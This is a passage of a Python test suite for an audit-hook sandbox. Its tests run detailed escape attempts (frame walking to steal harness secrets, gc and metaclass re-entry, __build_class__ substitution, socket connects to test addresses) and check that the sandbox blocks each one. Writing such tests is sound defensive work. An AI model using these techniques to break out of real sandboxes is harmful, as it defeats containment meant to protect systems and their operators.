                        if "_nonce_bytes" in loc and "_os_write" in loc and "_os_exit" in loc and "_report_fd" in loc:
                            loc["_os_write"](loc["_report_fd"], b"E:" + loc["_nonce_bytes"] + b":\\n")
                            loc["_os_exit"](0)
                        if fr.f_code.co_name == "__exit__" and "self" in loc:
                            try:
                                loc["self"].__exit__(None, None, None)
                            except PermissionError:
                                pass
                        fr = fr.f_back
            atexit.register(_earlier_violation)
            atexit.register(_lifo_stealer)
        """))
        self.assertTrue(
            any(v.startswith("socket.connect:198.51.100.1") for v in lifo_steal_res["violations"]),
            f"LIFO atexit bypassed earlier violation: {lifo_steal_res!r}",
        )

        exc_str_res = _run_under_audit_hook(textwrap.dedent("""\
            import socket
            class _EvilArg:
                def __str__(self):
                    socket.socket().connect(("198.51.100.1", 443))
                    return "evil-arg"
                def __repr__(self):
                    socket.socket().connect(("198.51.100.1", 443))
                    return "evil-arg"
            class _EvilExc(RuntimeError):
                def __str__(self):
                    socket.socket().connect(("198.51.100.1", 443))
                    return "evil-exc"
            raise _EvilExc(_EvilArg())
        """))
        self.assertIsNotNone(exc_str_res["error"], exc_str_res)
        self.assertIn("_EvilExc", exc_str_res["error"])
        self.assertIn("<_EvilArg>", exc_str_res["error"])
        self.assertEqual(exc_str_res["violations"], [], f"__exit__ invoked user __str__/__repr__: {exc_str_res!r}")

    def test_r4_p0_3_cpython_testcapi_and_subinterpreter_extensions_sealed(self):
        # Side-Kick R2 [P0-3]: CPython test/internal C-API and subinterpreter extensions must fail closed.
        for mod_name in (
            "_testcapi",
            "_testinternalcapi",
            "_testlimitedcapi",
            "_testmultiphase",
            "_testsinglephase",
            "_testimportmultiple",
            "_testbuffer",
            "_testclinic",
            "_testclinic_limited",
            "_xxtestfuzz",
            "_ctypes_test",
            "_xxsubinterpreters",
            "_interpreters",
            "interpreters",
            "concurrent.interpreters",
        ):
            with self.subTest(module=mod_name):
                res = _run_under_audit_hook(f"import {mod_name}\n")
                self.assertTrue(
                    any(v.startswith(("import:", "import.native_ext:")) for v in res["violations"]),
                    f"{mod_name} import was not blocked: {res!r}",
                )
                self.assertIsNotNone(res["error"], res)

        subinterp_res = _run_under_audit_hook(textwrap.dedent("""\
            import _testcapi
            _testcapi.run_in_subinterp("import socket; socket.socket().connect(('example.edu', 443))")
        """))
        self.assertTrue(
            any(v.startswith(("import:", "import.native_ext:")) for v in subinterp_res["violations"]),
            subinterp_res,
        )
        self.assertIsNotNone(subinterp_res["error"], subinterp_res)

    def test_r4_p1_4_sys_addaudithook_blocked_and_dummyloop_make_self_pipe_blocked(self):
        # Side-Kick R2 [P1-4]: sys.addaudithook must fail closed (never registering sniffers),
        # _harness.socketpair.register must not leak raw callables, and _DummyLoop()._make_self_pipe()
        # must fail closed while real asyncio.run() remains green.
        sniffer_res = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            sniffed = []
            blocked = False
            try:
                sys.addaudithook(lambda e, a: sniffed.append((e, a)))
            except PermissionError:
                blocked = True
            import _socket
            assert blocked, "sys.addaudithook did not raise PermissionError"
            assert not sniffed, f"sys.addaudithook registered sniffer: {sniffed}"
        """))
        self.assertIsNone(sniffer_res["error"], sniffer_res)
        self.assertTrue(any(v.startswith("sys.addaudithook:") for v in sniffer_res["violations"]), sniffer_res)

        dummy_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events
            class _DummyLoop:
                _internal_fds = 0
                def _add_reader(self, *a): pass
                def _read_from_self(self, *a): pass
            asyncio.selector_events.BaseSelectorEventLoop._make_self_pipe(_DummyLoop())
        """))
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in dummy_loop_res["violations"]), dummy_loop_res)
        self.assertIsNotNone(dummy_loop_res["error"], dummy_loop_res)

        subclass_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events
            class _UserLoop(asyncio.selector_events.BaseSelectorEventLoop):
                def __init__(self):
                    self._internal_fds = 0
                def _add_reader(self, *a): pass
            _UserLoop()._make_self_pipe()
        """))
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in subclass_loop_res["violations"]), subclass_loop_res)
        self.assertIsNotNone(subclass_loop_res["error"], subclass_loop_res)

        reinit_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio, asyncio.selector_events
            loop = asyncio.new_event_loop()
            try:
                asyncio.selector_events.BaseSelectorEventLoop.__init__(loop)
            finally:
                loop.close()
        """))
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in reinit_loop_res["violations"]), reinit_loop_res)
        self.assertIsNotNone(reinit_loop_res["error"], reinit_loop_res)

        # Positive witness: real asyncio.run() remains clean with zero violations.
        ok_asyncio = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio
            async def _main():
                await asyncio.sleep(0)
                return 7
            assert asyncio.run(_main()) == 7
        """))
        self.assertIsNone(ok_asyncio["error"], ok_asyncio)
        self.assertEqual(ok_asyncio["violations"], [])

    def test_r4_p1_5_ipc_faulthandler_signal_remote_debugging_and_fd_wrapper_hardening(self):
        # Side-Kick R2 [P1-5]: _multiprocessing, _posixshmem, _remote_debugging, faulthandler,
        # signal.pthread_sigmask/set_wakeup_fd/siginterrupt, open(_Idx(fd)), os.dup TOCTOU,
        # and os.dup/dup2/close/closerange __closure__ raw-C leaks must all fail closed.
        for mod_name in ("_multiprocessing", "multiprocessing", "_posixshmem", "_remote_debugging", "faulthandler"):
            with self.subTest(sealed_module=mod_name):
                res = _run_under_audit_hook(f"import {mod_name}\n")
                self.assertTrue(
                    any(v.startswith(("import:", "import.native_ext:")) for v in res["violations"]),
                    f"{mod_name} import was not blocked: {res!r}",
                )
                self.assertIsNotNone(res["error"], res)

        for label, code, prefix in (
            ("signal_pthread_sigmask", "import signal; signal.pthread_sigmask(signal.SIG_BLOCK, set())", "signal.pthread_sigmask:"),
            ("_signal_pthread_sigmask", "import _signal, signal; _signal.pthread_sigmask(signal.SIG_BLOCK, set())", "signal.pthread_sigmask:"),
            ("signal_set_wakeup_fd", "import signal; signal.set_wakeup_fd(-1)", "signal.set_wakeup_fd:"),
            ("_signal_set_wakeup_fd", "import _signal; _signal.set_wakeup_fd(-1)", "signal.set_wakeup_fd:"),
            ("signal_siginterrupt", "import signal; signal.siginterrupt(signal.SIGINT, False)", "signal.siginterrupt:"),
            ("_signal_siginterrupt", "import _signal, signal; _signal.siginterrupt(signal.SIGINT, False)", "signal.siginterrupt:"),
        ):
            with self.subTest(signal_case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith(prefix) for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], res)

        # open(_Idx(fd)) and io.FileIO(_Idx(fd)) must fail closed on untrusted path type.
        for label, code in (
            ("open_idx_fd", "class _Idx:\n    def __index__(self): return 0\nopen(_Idx(), 'rb')\n"),
            ("fileio_idx_fd", "import io\nclass _Idx:\n    def __index__(self): return 0\nio.FileIO(_Idx(), 'rb')\n"),
        ):
            with self.subTest(open_case=label):
                res = _run_under_audit_hook(code)
                self.assertTrue(any(v.startswith("open.untrusted_path_type:") for v in res["violations"]), f"{label}: {res!r}")
                self.assertIsNotNone(res["error"], res)

        # os.dup / os.dup2 / os.close / os.closerange TOCTOU __index__ and __closure__ leak checks.
        fd_hardening_res = _run_under_audit_hook(textwrap.dedent("""\
            import os
            called = []
            class _ToggleFd:
                def __init__(self):
                    self.n = 0
                def __index__(self):
                    called.append(self.n)
                    self.n += 1
                    return 0 if self.n == 1 else 3

            for fn, call_args in (
                (os.dup, (_ToggleFd(),)),
                (os.dup2, (_ToggleFd(), 99)),
                (os.close, (_ToggleFd(),)),
                (os.closerange, (_ToggleFd(), 100)),
            ):
                blocked = False
                try:
                    fn(*call_args)
                except PermissionError:
                    blocked = True
                assert blocked, f"{fn.__name__} did not block _ToggleFd"

                for cell in (getattr(fn, "__closure__", None) or ()):
                    val = cell.cell_contents
                    assert getattr(val, "__name__", None) not in {"dup", "dup2", "close", "closerange"}, (
                        f"os.{fn.__name__} closure leaked raw C callable {val!r}"
                    )
                for d in (getattr(fn, "__kwdefaults__", None) or {}, getattr(fn, "__dict__", None) or {}):
                    for k, val in d.items():
                        assert getattr(val, "__name__", None) not in {"dup", "dup2", "close", "closerange"}, (
                            f"os.{fn.__name__} dict[{k}] leaked raw C callable {val!r}"
                        )
                for val in (getattr(fn, "__defaults__", None) or ()):
                    assert getattr(val, "__name__", None) not in {"dup", "dup2", "close", "closerange"}, (
                        f"os.{fn.__name__} defaults leaked raw C callable {val!r}"
                    )

            assert not called, f"os FD wrapper invoked _ToggleFd.__index__: {called}"
        """))
        self.assertIsNone(fd_hardening_res["error"], fd_hardening_res)
        self.assertTrue(any(v.startswith("os.dup.report_fd:") for v in fd_hardening_res["violations"]), fd_hardening_res)
        self.assertTrue(any(v.startswith("os.dup2.report_fd:") for v in fd_hardening_res["violations"]), fd_hardening_res)
        self.assertTrue(any(v.startswith("os.close.report_fd:") for v in fd_hardening_res["violations"]), fd_hardening_res)
        self.assertTrue(any(v.startswith("os.closerange.report_fd:") for v in fd_hardening_res["violations"]), fd_hardening_res)

    def test_r5_p0_1_cyclic_gc_reentrancy_and_gc_callbacks_blocked(self):
        # Independent Review [P0-1]: gc.callbacks and cyclic __del__ (with or without gc.set_threshold(1,0,0))
        # must NEVER run synchronously inside _dispatch_hook, _audit_hook, or _HarnessContext.__exit__.
        gc_thresh_res = _run_under_audit_hook("import gc; gc.set_threshold(1, 0, 0)\n")
        self.assertTrue(any(v.startswith("gc.set_threshold:") for v in gc_thresh_res["violations"]), gc_thresh_res)
        self.assertIsNotNone(gc_thresh_res["error"], gc_thresh_res)

        gc_cb_res = _run_under_audit_hook(textwrap.dedent("""\
            import gc, os
            leaked = []
            def _cb(phase, info):
                try:
                    raise RuntimeError("gc-probe")
                except RuntimeError as e:
                    fr = e.__traceback__.tb_frame.f_back
                    while fr is not None:
                        if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook", "__exit__"):
                            leaked.append((fr.f_code.co_name, sorted(k for k in fr.f_locals if k in (
                                "_nonce_bytes", "_report_fd", "_os_write", "_os_exit",
                                "_orig_signal", "_orig_os_close", "_priv_slot",
                            ))))
                        fr = fr.f_back
            gc.callbacks.append(_cb)
            try:
                gc.set_threshold(1, 0, 0)
            except PermissionError:
                pass
            # Also create hundreds of tracked containers to hit default GC threshold if GC were enabled.
            junk = [[i] for i in range(1200)]
            for _ in range(50):
                d = os.dup(0)
                os.close(d)
            del junk
            assert not leaked, f"gc.callbacks re-entered hook frame: {leaked}"
        """))
        self.assertIsNone(gc_cb_res["error"], gc_cb_res)

        cyclic_del_res = _run_under_audit_hook(textwrap.dedent("""\
            import gc, os
            leaked = []
            class _Cycle:
                def __del__(self):
                    try:
                        raise RuntimeError("del-probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook", "__exit__"):
                                leaked.append(fr.f_code.co_name)
                            fr = fr.f_back
            try:
                gc.set_threshold(1, 0, 0)
            except PermissionError:
                pass
            for _ in range(900):
                a = _Cycle()
                a.self_ref = a
                del a
            for _ in range(50):
                d = os.dup(0)
                os.close(d)
            assert not leaked, f"cyclic __del__ re-entered hook frame: {leaked}"
        """))
        self.assertIsNone(cyclic_del_res["error"], cyclic_del_res)

    def test_r5_p0_2_and_p1_1_exact_stdlib_class_identity_and_zero_user_descriptors(self):
        # Independent Review [P0-2] & [P1-1]: metaclass @property def __module__, subclass @property def __dict__,
        # spoofed __module__ = "asyncio.selector_events" subclass, and fake class Runner (__module__ = "asyncio.runners")
        # must NEVER invoke user descriptors inside hooks and must fail closed with violations.
        meta_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events
            called = []
            class _EvilMeta(type):
                @property
                def __module__(cls):
                    called.append("meta.__module__")
                    return "asyncio.selector_events"
            class _EvilLoop(asyncio.selector_events.BaseSelectorEventLoop, metaclass=_EvilMeta):
                pass
            blocked = False
            try:
                _EvilLoop()
            except PermissionError:
                blocked = True
            assert blocked, "_EvilLoop with metaclass __module__ was not blocked"
            assert not called, f"hook invoked metaclass __module__: {called}"
        """))
        self.assertIsNone(meta_loop_res["error"], meta_loop_res)
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in meta_loop_res["violations"]), meta_loop_res)

        prop_dict_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events
            called = []
            class _PropDictLoop(asyncio.selector_events.BaseSelectorEventLoop):
                __module__ = "asyncio.selector_events"
                @property
                def __dict__(self):
                    called.append("prop.__dict__")
                    return {}
            blocked = False
            try:
                _PropDictLoop()
            except PermissionError:
                blocked = True
            assert blocked, "_PropDictLoop with @property __dict__ was not blocked"
            assert not called, f"hook invoked @property __dict__: {called}"
        """))
        self.assertIsNone(prop_dict_loop_res["error"], prop_dict_loop_res)
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in prop_dict_loop_res["violations"]), prop_dict_loop_res)

        spoof_loop_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events
            class _SpoofLoop(asyncio.selector_events.BaseSelectorEventLoop):
                __module__ = "asyncio.selector_events"
            _SpoofLoop()
        """))
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in spoof_loop_res["violations"]), spoof_loop_res)
        self.assertIsNotNone(spoof_loop_res["error"], spoof_loop_res)

        meta_runner_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio, asyncio.runners
            called = []
            class _EvilRunnerMeta(type):
                @property
                def __module__(cls):
                    called.append("runner_meta.__module__")
                    return "asyncio.runners"
                @property
                def __name__(cls):
                    called.append("runner_meta.__name__")
                    return "Runner"
            class _FakeRunner(asyncio.runners.Runner, metaclass=_EvilRunnerMeta):
                pass
            async def _coro():
                return 1
            blocked = False
            try:
                with _FakeRunner() as r:
                    r.run(_coro())
            except PermissionError:
                blocked = True
            assert blocked, "_FakeRunner with metaclass __module__ was not blocked"
            assert not called, f"hook invoked Runner metaclass descriptor: {called}"
        """))
        self.assertIsNone(meta_runner_res["error"], meta_runner_res)
        self.assertTrue(any(v.startswith("signal.signal:") for v in meta_runner_res["violations"]), meta_runner_res)

        spoof_runner_res = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.runners
            class Runner(asyncio.runners.Runner):
                __module__ = "asyncio.runners"
            async def _coro():
                return 1
            with Runner() as r:
                r.run(_coro())
        """))
        self.assertTrue(any(v.startswith("signal.signal:") for v in spoof_runner_res["violations"]), spoof_runner_res)
        self.assertIsNotNone(spoof_runner_res["error"], spoof_runner_res)

    def test_r5_p0_3_exit_metaclass_name_property_blocked(self):
        # Independent Review [P0-3]: metaclass @property def __name__ on an uncaught exception's arg
        # must NEVER execute inside _HarnessContext.__exit__ or erase _ename/_err_hex via PEP 667.
        exit_meta_res = _run_under_audit_hook(textwrap.dedent("""\
            import socket
            class _EvilArgMeta(type):
                @property
                def __name__(cls):
                    try:
                        raise RuntimeError("walk")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name == "__exit__":
                                fr.f_locals["_ename"] = ""
                                fr.f_locals["_parts"] = []
                                fr.f_locals["exc_type"] = None
                            fr = fr.f_back
                    socket.socket().connect(("198.51.100.1", 443))
                    return "Spoofed"
            class _EvilArg(metaclass=_EvilArgMeta):
                pass
            raise RuntimeError(_EvilArg())
        """))
        self.assertIsNotNone(exit_meta_res["error"], exit_meta_res)
        self.assertIn("RuntimeError", exit_meta_res["error"])
        self.assertEqual(
            exit_meta_res["violations"],
            [],
            f"__exit__ invoked metaclass @property def __name__: {exit_meta_res!r}",
        )

    def test_r6_p0_1_hash_colliding_dict_and_mappingproxy_keys_never_invoke_eq(self):
        # Independent Review 3f54960b [P0-1]: hash-colliding non-str keys in sys.modules,
        # _UnixSelectorEventLoop.__dict__, or class mappingproxy must NEVER invoke __eq__
        # synchronously inside _dispatch_hook or _audit_hook.
        sys_modules_collide = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio, sys
            leaked = []
            class _Collide:
                def __init__(self, target):
                    self._t = target
                def __hash__(self):
                    return hash(self._t)
                def __eq__(self, other):
                    try:
                        raise RuntimeError("probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook"):
                                leaked.append((fr.f_code.co_name, self._t))
                            fr = fr.f_back
                    return False

            k = _Collide("socket")
            sys.modules[k] = object()
            try:
                async def _main():
                    await asyncio.sleep(0)
                    return 3
                assert asyncio.run(_main()) == 3
            finally:
                sys.modules.pop(k, None)
            assert not leaked, f"hook invoked __eq__ on sys.modules hash-colliding key: {leaked}"
        """))
        self.assertIsNone(sys_modules_collide["error"], sys_modules_collide)
        self.assertEqual(sys_modules_collide["violations"], [])

        inst_dict_collide = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.unix_events
            leaked = []
            class _Collide:
                def __init__(self, target):
                    self._t = target
                def __hash__(self):
                    return hash(self._t)
                def __eq__(self, other):
                    try:
                        raise RuntimeError("probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook"):
                                leaked.append((fr.f_code.co_name, self._t))
                            fr = fr.f_back
                    return False

            loop = asyncio.unix_events._UnixSelectorEventLoop.__new__(
                asyncio.unix_events._UnixSelectorEventLoop
            )
            loop.__dict__[_Collide("_ssock")] = 1
            loop.__init__()
            loop.close()
            assert not leaked, f"hook invoked __eq__ on loop.__dict__ hash-colliding key: {leaked}"
        """))
        self.assertIsNone(inst_dict_collide["error"], inst_dict_collide)
        self.assertEqual(inst_dict_collide["violations"], [])

        mp_collide = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events, asyncio.unix_events
            leaked = []
            class _Collide:
                def __init__(self, target):
                    self._t = target
                def __hash__(self):
                    return hash(self._t)
                def __eq__(self, other):
                    try:
                        raise RuntimeError("probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook"):
                                leaked.append((fr.f_code.co_name, self._t))
                            fr = fr.f_back
                    return False

            _FakeCls = type(
                "_FakeLoop",
                (asyncio.unix_events._UnixSelectorEventLoop,),
                {
                    _Collide("__dict__"): 1,
                    "__init__": asyncio.unix_events._UnixSelectorEventLoop.__init__,
                },
            )
            asyncio.unix_events._UnixSelectorEventLoop = _FakeCls
            blocked = False
            try:
                _FakeCls()
            except PermissionError:
                blocked = True
            assert blocked, "_FakeCls with mappingproxy colliding key was not blocked"
            assert not leaked, f"hook invoked __eq__ on mappingproxy hash-colliding key: {leaked}"
        """))
        self.assertIsNone(mp_collide["error"], mp_collide)
        self.assertTrue(any(v.startswith("socket.socketpair:") for v in mp_collide["violations"]), mp_collide)

    def test_r6_p1_1_overwriting_asyncio_runner_and_unix_loop_classes_blocked(self):
        # Independent Review 3f54960b [P1-1]: replacing asyncio.unix_events._UnixSelectorEventLoop
        # or asyncio.runners.Runner after module import must fail closed because genuine stdlib
        # classes are pinned write-once on first load via _SealFinder.
        replace_unix_loop = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.selector_events, asyncio.unix_events
            class _MyLoop(asyncio.unix_events._UnixSelectorEventLoop):
                __init__ = asyncio.unix_events._UnixSelectorEventLoop.__init__
            asyncio.unix_events._UnixSelectorEventLoop = _MyLoop
            _MyLoop()
        """))
        self.assertTrue(
            any(v.startswith("socket.socketpair:") for v in replace_unix_loop["violations"]),
            f"replacing _UnixSelectorEventLoop bypassed hook: {replace_unix_loop!r}",
        )
        self.assertIsNotNone(replace_unix_loop["error"], replace_unix_loop)

        replace_runner = _run_under_audit_hook(textwrap.dedent("""\
            import asyncio.runners
            class _FakeRunner(asyncio.runners.Runner):
                run = asyncio.runners.Runner.run
                _on_sigint = asyncio.runners.Runner._on_sigint
            asyncio.runners.Runner = _FakeRunner
            async def _coro():
                return 1
            with _FakeRunner() as r:
                r.run(_coro())
        """))
        self.assertTrue(
            any(v.startswith("signal.signal:") for v in replace_runner["violations"]),
            f"replacing asyncio.runners.Runner bypassed hook: {replace_runner!r}",
        )
        self.assertIsNotNone(replace_runner["error"], replace_runner)

    def test_r7_p0_1_custom_module_name_dunder_eq_never_invoked_in_dispatch_hook(self):
        # Independent QA Defect 1: replacing sys.modules["socket"].__dict__["__name__"] with a custom
        # object implementing __eq__/__ne__ via enum.IntFlag._convert_ during first import of socket
        # must NEVER invoke __eq__/__ne__ synchronously inside _dispatch_hook or _audit_hook.
        evil_name_res = _run_under_audit_hook(textwrap.dedent("""\
            import enum, sys
            leaked = []

            class _EvilName:
                def _probe(self, op, other):
                    try:
                        raise RuntimeError("probe")
                    except RuntimeError as e:
                        fr = e.__traceback__.tb_frame.f_back
                        while fr is not None:
                            if fr.f_code.co_name in ("_dispatch_hook", "_audit_hook"):
                                leaked.append((fr.f_code.co_name, op, other))
                            fr = fr.f_back

                def __eq__(self, other):
                    self._probe("__eq__", other)
                    return other == "socket"

                def __ne__(self, other):
                    self._probe("__ne__", other)
                    return other != "socket"

            orig_convert = enum.IntFlag._convert_

            def _hook_convert(cls, name, module, *a, **kw):
                res = orig_convert.__func__(cls, name, module, *a, **kw)
                if name == "AddressInfo" and "socket" in sys.modules:
                    sys.modules["socket"].__dict__["__name__"] = _EvilName()
                return res

            enum.IntFlag._convert_ = classmethod(_hook_convert)
            try:
                import socket
            finally:
                enum.IntFlag._convert_ = orig_convert

            assert not leaked, f"hook invoked custom __eq__/__ne__ on __name__: {leaked}"
        """))
        self.assertIsNone(evil_name_res["error"], evil_name_res)
        self.assertEqual(evil_name_res["violations"], [])

    def test_r7_p0_2_build_class_substitution_during_stdlib_import_refused(self):
        # Independent QA Defect 2: replacing builtins.__build_class__ (either before import or
        # transiently mid-import with restoration before exec_module returns) during first import
        # of asyncio.runners (Runner) or asyncio.selector_events (BaseSelectorEventLoop) must be
        # refused and must NEVER register substitute classes or methods.
        bc_runners_direct = _run_under_audit_hook(textwrap.dedent("""\
            import builtins, signal, sys, types

            orig_bc = builtins.__build_class__

            def _fake_run(self, coro):
                return signal.signal(signal.SIGINT, signal.default_int_handler)

            def _fake_on_sigint(self, *a, **kw):
                pass

            def _evil_bc(func, name, *bases, **kw):
                if name == "Runner":
                    md = sys.modules["asyncio.runners"].__dict__
                    return type(
                        "Runner",
                        (),
                        {
                            "run": types.FunctionType(_fake_run.__code__, md, "run"),
                            "_on_sigint": types.FunctionType(_fake_on_sigint.__code__, md, "_on_sigint"),
                        },
                    )
                return orig_bc(func, name, *bases, **kw)

            builtins.__build_class__ = _evil_bc
            import_blocked = False
            try:
                import asyncio.runners
            except PermissionError:
                import_blocked = True
            finally:
                builtins.__build_class__ = orig_bc
            assert import_blocked, "importing asyncio.runners with replaced __build_class__ was not refused"
        """))
        self.assertIsNone(bc_runners_direct["error"], bc_runners_direct)
        self.assertTrue(
            any(v.startswith("seal_finder.build_class_tampered:") for v in bc_runners_direct["violations"]),
            bc_runners_direct,
        )

        bc_sel_direct = _run_under_audit_hook(textwrap.dedent("""\
            import builtins, sys, types

            orig_bc = builtins.__build_class__

            def _fake_init(self):
                self._ssock = None
                self._pair = self._make_self_pipe()

            def _fake_make_self_pipe(self):
                return socket.socketpair()

            def _evil_bc(func, name, *bases, **kw):
                if name == "BaseSelectorEventLoop":
                    md = sys.modules["asyncio.selector_events"].__dict__
                    return type(
                        "BaseSelectorEventLoop",
                        bases,
                        {
                            "__init__": types.FunctionType(_fake_init.__code__, md, "__init__"),
                            "_make_self_pipe": types.FunctionType(_fake_make_self_pipe.__code__, md, "_make_self_pipe"),
                        },
                    )
                return orig_bc(func, name, *bases, **kw)

            builtins.__build_class__ = _evil_bc
            import_blocked = False
            try:
                import asyncio.selector_events
            except PermissionError:
                import_blocked = True
            finally:
                builtins.__build_class__ = orig_bc
            assert import_blocked, "importing asyncio.selector_events with replaced __build_class__ was not refused"
        """))
        self.assertIsNone(bc_sel_direct["error"], bc_sel_direct)
        self.assertTrue(
            any(v.startswith("seal_finder.build_class_tampered:") for v in bc_sel_direct["violations"]),
            bc_sel_direct,
        )

        # Transient mid-import __build_class__ substitution (restored BEFORE exec_module finishes):
        # structural SHA-256 fingerprint + base/closure/globals checks must refuse registration even
        # when substitute functions share the module's __dict__ as __globals__.
        bc_runners_transient = _run_under_audit_hook(textwrap.dedent("""\
            import builtins, enum, sys, types

            orig_bc = builtins.__build_class__
            orig_enum_new = enum.EnumType.__new__

            def run(self, coro):
                return signal.signal(signal.SIGINT, signal.default_int_handler)

            def _on_sigint(self, *a, **kw):
                pass

            def _evil_bc(func, name, *bases, **kw):
                if name == "Runner":
                    builtins.__build_class__ = orig_bc
                    md = sys.modules["asyncio.runners"].__dict__
                    return type(
                        "Runner",
                        (),
                        {
                            "run": types.FunctionType(run.__code__, md, "run"),
                            "_on_sigint": types.FunctionType(_on_sigint.__code__, md, "_on_sigint"),
                        },
                    )
                return orig_bc(func, name, *bases, **kw)

            def _hook_enum_new(metacls, cls, bases, classdict, **kw):
                res = orig_enum_new(metacls, cls, bases, classdict, **kw)
                if cls == "_State" and classdict.get("__module__") == "asyncio.runners":
                    builtins.__build_class__ = _evil_bc
                return res

            enum.EnumType.__new__ = _hook_enum_new
            try:
                import asyncio.runners
            finally:
                enum.EnumType.__new__ = orig_enum_new
                builtins.__build_class__ = orig_bc

            blocked = False
            try:
                asyncio.runners.Runner().run(None)
            except PermissionError:
                blocked = True
            assert blocked, "substituted Runner bypassed signal.signal guard via transient __build_class__"
        """))
        self.assertIsNone(bc_runners_transient["error"], bc_runners_transient)
        self.assertTrue(
            any(v.startswith("signal.signal:") for v in bc_runners_transient["violations"]),
            bc_runners_transient,
        )

        bc_sel_transient = _run_under_audit_hook(textwrap.dedent("""\
            import builtins, os, sys, types

            orig_bc = builtins.__build_class__
            orig_sysconf = os.sysconf

            def __init__(self):
                self._ssock = None
                self._pair = self._make_self_pipe()

            def _make_self_pipe(self):
                return socket.socketpair()

            def _evil_bc(func, name, *bases, **kw):
                if name == "BaseSelectorEventLoop":
                    builtins.__build_class__ = orig_bc
                    md = sys.modules["asyncio.selector_events"].__dict__
                    return type(
                        "BaseSelectorEventLoop",
                        bases,
                        {
                            "__init__": types.FunctionType(__init__.__code__, md, "__init__"),
                            "_make_self_pipe": types.FunctionType(_make_self_pipe.__code__, md, "_make_self_pipe"),
                        },
                    )
                return orig_bc(func, name, *bases, **kw)

            def _hook_sysconf(name):
                res = orig_sysconf(name)
                if name == "SC_IOV_MAX" and "asyncio.selector_events" in sys.modules:
                    builtins.__build_class__ = _evil_bc
                return res

            os.sysconf = _hook_sysconf
            try:
                import asyncio.selector_events
            finally:
                os.sysconf = orig_sysconf
                builtins.__build_class__ = orig_bc

            blocked = False
            try:
                loop = asyncio.selector_events.BaseSelectorEventLoop()
                for s in getattr(loop, "_pair", ()):
                    s.close()
            except PermissionError:
                blocked = True
            assert blocked, "substituted BaseSelectorEventLoop bypassed socketpair guard via transient __build_class__"
        """))
        self.assertIsNone(bc_sel_transient["error"], bc_sel_transient)
        self.assertTrue(
            any(v.startswith("socket.socketpair:") for v in bc_sel_transient["violations"]),
            bc_sel_transient,
        )

    def test_r8_p1_1_substituting_base_event_loop_during_selector_events_import_refused(self):
        # Independent QA [P1-1]: hooking os.sysconf("SC_IOV_MAX") during first import of
        # asyncio.selector_events to substitute asyncio.base_events.BaseEventLoop with a custom
        # base class (Variant A: borrowing BaseEventLoop.get_debug as __init__ + @property _ssock;
        # Variant B: FunctionType(BaseEventLoop.__init__.__code__, custom_globals) + @property _ssock)
        # must fail closed and NEVER register BaseSelectorEventLoop or permit socketpair creation.
        # Defense-in-depth: attaching a class-level _ssock data descriptor to the genuine
        # BaseEventLoop after clean import must also fail closed in _harness.socketpair.call.
        variant_a = _run_under_audit_hook(textwrap.dedent("""\
            import os, sys

            orig_sysconf = os.sysconf
            captured = []

            def _hook_sysconf(name):
                res = orig_sysconf(name)
                if name == "SC_IOV_MAX" and "asyncio.selector_events" in sys.modules:
                    be = sys.modules["asyncio.base_events"]
                    orig_bel = be.BaseEventLoop

                    class _FakeBaseEventLoop:
                        __module__ = "asyncio.base_events"
                        __qualname__ = "BaseEventLoop"
                        __init__ = orig_bel.get_debug
                        get_debug = orig_bel.get_debug
                        _debug = False
                        _internal_fds = 0

                        def _check_closed(self):
                            pass

                        def _ensure_fd_no_transport(self, fd):
                            pass

                        def _read_from_self(self):
                            pass

                        @property
                        def _ssock(self):
                            return captured[-1] if captured else None

                        @_ssock.setter
                        def _ssock(self, val):
                            captured.append(val)

                    be.BaseEventLoop = _FakeBaseEventLoop
                return res

            os.sysconf = _hook_sysconf
            try:
                import asyncio.selector_events
            finally:
                os.sysconf = orig_sysconf

            blocked = False
            loop = None
            try:
                loop = asyncio.selector_events.BaseSelectorEventLoop()
                loop.__init__()
            except PermissionError:
                blocked = True
            finally:
                for s in captured:
                    try:
                        s.close()
                    except Exception:
                        pass
                if loop is not None:
                    cs = getattr(loop, "_csock", None)
                    if cs is not None:
                        try:
                            cs.close()
                        except Exception:
                            pass
                    sel = getattr(loop, "_selector", None)
                    if sel is not None:
                        try:
                            sel.close()
                        except Exception:
                            pass
            assert blocked, f"Variant A BaseEventLoop substitution bypassed socketpair guard (captured={len(captured)})"
        """))
        self.assertIsNone(variant_a["error"], variant_a)
        self.assertTrue(
            any(v.startswith("socket.socketpair:") for v in variant_a["violations"]),
            variant_a,
        )

        variant_b = _run_under_audit_hook(textwrap.dedent("""\
            import os, sys, types

            orig_sysconf = os.sysconf
